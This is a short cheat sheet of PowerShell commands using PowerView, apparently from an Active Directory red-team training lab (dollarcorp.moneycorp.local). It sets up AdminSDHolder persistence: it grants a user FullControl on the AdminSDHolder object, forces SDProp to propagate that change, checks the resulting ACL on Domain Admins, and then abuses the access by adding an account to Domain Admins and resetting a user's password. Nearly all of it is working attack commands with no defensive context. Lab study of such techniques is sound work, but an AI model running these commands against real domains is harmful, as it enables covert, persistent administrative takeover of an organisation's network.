**Add FullControl permissions for a user to the AdminSDHolder using PowerView as DA:**
```powershell
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,dc=dollarcorp,dc=moneycorp,dc=local' -PrincipalIdentity user -Rights All -PrincipalDomain dollarcorp.moneycorp.local -TargetDomain dollarcorp.moneycorp.local -Verbose
```

**Run SDProp manually using Invoke-SDPropagator.ps1:**
```powershell
Invoke-SDPropagator -timeoutMinutes 1 -showProgress -Verbose
```

**Check the Domain Admins permission as normal user:**
```powershell
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs | ForEach-Object {$_ | Add-Member NoteProperty 'IdentityName' $(Convert-SidToName $_.SecurityIdentifier);$_} | ?{$_.IdentityName -match "user"}
```

**Abusing FullControl using PowerView:**
```powershell
Add-DomainGroupMember -Identity 'Domain Admins' -Members testda -Verbose
```

**Abusing ResetPassword using PowerView:**
```powershell
Set-DomainUserPassword -Identity testda -AccountPassword (ConvertTo-SecureString "Password@123" -AsPlainText -Force) -Verbose
```
